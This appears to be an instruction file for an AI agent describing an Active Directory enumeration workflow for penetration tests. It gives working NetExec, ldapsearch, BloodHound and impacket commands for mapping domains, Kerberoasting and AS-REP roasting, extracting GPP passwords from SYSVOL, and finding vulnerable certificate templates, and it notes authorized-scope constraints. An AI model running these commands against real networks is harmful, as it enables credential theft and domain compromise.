---
name: active-directory-enumeration
description: >
  BloodHound/SharpHound data collection, AD user/group/computer enumeration,
  GPO enumeration, trust relationship mapping, SPN discovery for Kerberoasting,
  ACL analysis, PowerView/ADModule usage, NetExec AD modules. Use when
  enumerating Active Directory environments or mapping AD attack paths.
---

# Active Directory Enumeration

## Purpose

Perform comprehensive enumeration of Active Directory environments to map
users, groups, computers, trust relationships, Group Policy Objects, service
principal names, access control lists, and attack paths. Active Directory is
the central identity and access management system in most enterprise Windows
environments, and thorough enumeration is essential for identifying privilege
escalation paths, lateral movement opportunities, and domain compromise vectors.

## Prerequisites

- Network access to domain controllers (TCP 389/636, 88, 135, 445, 3268/3269)
- Tools installed: BloodHound, SharpHound (or bloodhound-python), NetExec
  (formerly CrackMapExec), ldapsearch, rpcclient, impacket suite, kerbrute,
  windapsearch, adidnsdump, PowerView (for Windows), ADModule (for Windows)
- At least one set of valid domain credentials (low-privilege domain user)
- Knowledge of the target domain name and DC addresses
- Neo4j database for BloodHound analysis
- Understanding of Active Directory structure (forests, domains, OUs, GPOs)

## Core Workflow

### Phase 1: Domain Discovery and Initial Reconnaissance

Identify domain controllers, domain structure, and basic configuration.

1. Discover domain controllers:
   ```
   nmap -p 88,389,636,445,3268 --open -sV -oA dc-discovery <target-range>
   ```

2. Identify domain controllers via DNS:
   ```
   dig SRV _ldap._tcp.dc._msdcs.<domain>
   dig SRV _kerberos._tcp.<domain>
   ```

3. Enumerate domain information via LDAP:
   ```
   ldapsearch -x -H ldap://<dc-ip> -s base namingContexts
   ```

4. NetExec domain fingerprinting:
   ```
   netexec smb <dc-ip> -u '' -p ''
   ```

5. Identify domain functional level:
   ```
   ldapsearch -x -H ldap://<dc-ip> -b "" -s base \
     domainFunctionality forestFunctionality domainControllerFunctionality
   ```

6. Extract domain SID:
   ```
   rpcclient -U '<domain>\<username>%<password>' <dc-ip> -c "lsaquery"
   ```

7. NTLM information disclosure from SMB:
   ```
   netexec smb <dc-ip>
   ```

### Phase 2: User and Group Enumeration

Discover all domain users, groups, and their relationships.

1. Enumerate all domain users with NetExec:
   ```
   netexec smb <dc-ip> -u <username> -p <password> --users
   ```

2. RID brute-force for user enumeration:
   ```
   netexec smb <dc-ip> -u <username> -p <password> --rid-brute 10000
   ```

3. Enumerate domain groups:
   ```
   netexec smb <dc-ip> -u <username> -p <password> --groups
   ```

4. Enumerate privileged group members via LDAP:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(&(objectclass=group)(cn=Domain Admins))" member
   ```

5. Enumerate all privileged groups:
   ```
   for group in "Domain Admins" "Enterprise Admins" "Schema Admins" \
     "Account Operators" "Server Operators" "Backup Operators" \
     "DnsAdmins" "Exchange Windows Permissions"; do
     echo "=== ${group} ==="
     netexec smb <dc-ip> -u <username> -p <password> \
       --groups | grep -i "${group}"
   done
   ```

6. Find users with AdminCount=1 (previously or currently privileged):
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(&(objectclass=user)(adminCount=1))" sAMAccountName
   ```

7. Enumerate user descriptions (may contain passwords):
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(&(objectclass=user)(description=*))" \
     sAMAccountName description | grep -B1 -iE "pass|pwd|cred"
   ```

8. Windapsearch for user enumeration:
   ```
   windapsearch -d <domain> --dc <dc-ip> -u <username> -p <password> --da
   windapsearch -d <domain> --dc <dc-ip> -u <username> -p <password> -U
   ```

### Phase 3: Computer and Service Enumeration

Discover domain-joined computers, servers, and service accounts.

1. Enumerate all domain computers:
   ```
   netexec smb <dc-ip> -u <username> -p <password> --computers
   ```

2. Enumerate computers with operating system details:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(objectclass=computer)" \
     cn dNSHostName operatingSystem operatingSystemVersion
   ```

3. Find domain controllers:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' \
     "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))" \
     cn dNSHostName
   ```

4. SPN discovery for Kerberoasting:
   ```
   impacket-GetUserSPNs <domain>/<username>:<password> -dc-ip <dc-ip> -outputfile spn-hashes.txt
   ```

5. Find AS-REP roastable accounts:
   ```
   impacket-GetNPUsers <domain>/<username>:<password> -dc-ip <dc-ip> \
     -outputfile asrep-hashes.txt
   ```

6. Enumerate managed service accounts:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(objectclass=msDS-GroupManagedServiceAccount)" \
     sAMAccountName msDS-ManagedPasswordInterval
   ```

7. Find constrained delegation accounts:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(msDS-AllowedToDelegateTo=*)" \
     sAMAccountName msDS-AllowedToDelegateTo
   ```

8. Find unconstrained delegation accounts:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' \
     "(&(objectclass=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" \
     sAMAccountName
   ```

### Phase 4: BloodHound Data Collection and Analysis

Collect and analyze AD relationships for attack path mapping.

1. BloodHound-python data collection (from Linux):
   ```
   bloodhound-python -d <domain> -u <username> -p <password> \
     -dc <dc-hostname> -c All -ns <dc-ip> --zip
   ```

2. SharpHound collection (from Windows):
   ```
   SharpHound.exe -c All --domain <domain> --ldapusername <username> \
     --ldappassword <password> --outputdirectory C:\Temp\
   ```

3. Import data into BloodHound:
   ```
   # Start neo4j database
   sudo neo4j console
   # Launch BloodHound GUI and import the zip file
   bloodhound
   ```

4. Key BloodHound queries to run:
   - Find all Domain Admins
   - Shortest paths to Domain Admins from Owned principals
   - Find Kerberoastable users with paths to DA
   - Find computers where Domain Users are local admin
   - Find shortest path from Domain Users to high-value targets
   - Enumerate sessions for high-value targets

5. Custom Cypher queries for BloodHound:
   ```
   // Find all Kerberoastable users
   MATCH (u:User) WHERE u.hasspn=true RETURN u.name,u.serviceprincipalnames

   // Find users with DCSync rights
   MATCH p=()-[:DCSync|AllExtendedRights|GenericAll]->(:Domain) RETURN p

   // Find shortest path to DA
   MATCH p=shortestPath((u:User {owned:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@DOMAIN.LOCAL"})) RETURN p
   ```

6. NetExec BloodHound compatible data collection:
   ```
   netexec smb <dc-ip> -u <username> -p <password> --bloodhound -ns <dc-ip> -c All
   ```

### Phase 5: GPO and ACL Enumeration

Enumerate Group Policy Objects and access control configurations.

1. Enumerate all GPOs:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(objectclass=groupPolicyContainer)" \
     displayName gPCFileSysPath
   ```

2. Enumerate GPO permissions via NetExec:
   ```
   netexec smb <dc-ip> -u <username> -p <password> -M gpp_password
   netexec smb <dc-ip> -u <username> -p <password> -M gpp_autologin
   ```

3. Access SYSVOL for GPP files:
   ```
   smbclient //<dc-ip>/SYSVOL -U '<domain>\<username>%<password>' \
     -c "recurse ON; prompt OFF; mget *"
   ```

4. Search for credentials in SYSVOL/GPP:
   ```
   find /tmp/SYSVOL -name "*.xml" -exec grep -l "cpassword" {} \;
   ```

5. Enumerate password policy:
   ```
   netexec smb <dc-ip> -u <username> -p <password> --pass-pol
   ```

6. Enumerate LAPS configuration:
   ```
   netexec smb <dc-ip> -u <username> -p <password> -M laps
   ```

7. Check for RBCD (Resource-Based Constrained Delegation) attack surface:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(msDS-AllowedToActOnBehalfOfOtherIdentity=*)" \
     sAMAccountName msDS-AllowedToActOnBehalfOfOtherIdentity
   ```

### Phase 6: DNS and Additional AD Enumeration

Enumerate AD-integrated DNS and supplementary services.

1. AD-integrated DNS zone enumeration:
   ```
   adidnsdump -u '<domain>\<username>' -p '<password>' <dc-ip>
   ```

2. DNS zone transfer attempt:
   ```
   dig axfr <domain> @<dc-ip>
   ```

3. Enumerate AD Certificate Services (ADCS):
   ```
   netexec smb <dc-ip> -u <username> -p <password> -M adcs
   ```

4. Find vulnerable certificate templates (ESC1-ESC8):
   ```
   certipy find -u <username>@<domain> -p <password> -dc-ip <dc-ip> -vulnerable
   ```

5. Check for PrintNightmare and machine account quota:
   ```
   netexec smb <dc-ip> -u <username> -p <password> -M spooler
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(objectclass=domain)" ms-DS-MachineAccountQuota
   ```

## Quick Reference

| Task                          | Command                                                  |
|-------------------------------|----------------------------------------------------------|
| Domain user enumeration       | `netexec smb <dc> -u USER -p PASS --users`               |
| RID brute-force               | `netexec smb <dc> -u USER -p PASS --rid-brute`           |
| Group enumeration             | `netexec smb <dc> -u USER -p PASS --groups`              |
| Computer enumeration          | `netexec smb <dc> -u USER -p PASS --computers`           |
| Kerberoasting                 | `impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip <dc>`     |
| AS-REP roasting               | `impacket-GetNPUsers DOMAIN/USER:PASS -dc-ip <dc>`      |
| BloodHound collection         | `bloodhound-python -d DOM -u USER -p PASS -c All`       |
| Password policy               | `netexec smb <dc> -u USER -p PASS --pass-pol`            |
| GPP passwords                 | `netexec smb <dc> -u USER -p PASS -M gpp_password`      |
| ADCS vulnerable templates     | `certipy find -u USER@DOM -p PASS -dc-ip <dc> -vulnerable` |
| DNS zone dump                 | `adidnsdump -u 'DOM\USER' -p PASS <dc>`                  |
| Delegation enumeration        | LDAP query for `msDS-AllowedToDelegateTo`                |

## Constraints

- Always operate within the authorized scope of engagement.
- BloodHound data collection generates significant LDAP traffic and may
  trigger security monitoring.
- Kerberoasting and AS-REP roasting extract credential hashes; handle according
  to engagement rules.
- Account lockout policies apply; do not brute-force credentials.
- SharpHound execution on domain-joined hosts may be detected by EDR.
- SYSVOL access and GPP credential extraction should be performed carefully
  to avoid modifying Group Policy.
- BloodHound neo4j databases contain sensitive AD topology data; secure
  appropriately.
- Large AD environments may require hours for full BloodHound collection;
  scope collection methods appropriately.
- ADCS exploitation can issue certificates that persist beyond the engagement;
  coordinate with the client.
- Document all discovered attack paths, privileged accounts, misconfigurations,
  and collected hashes for the engagement report.
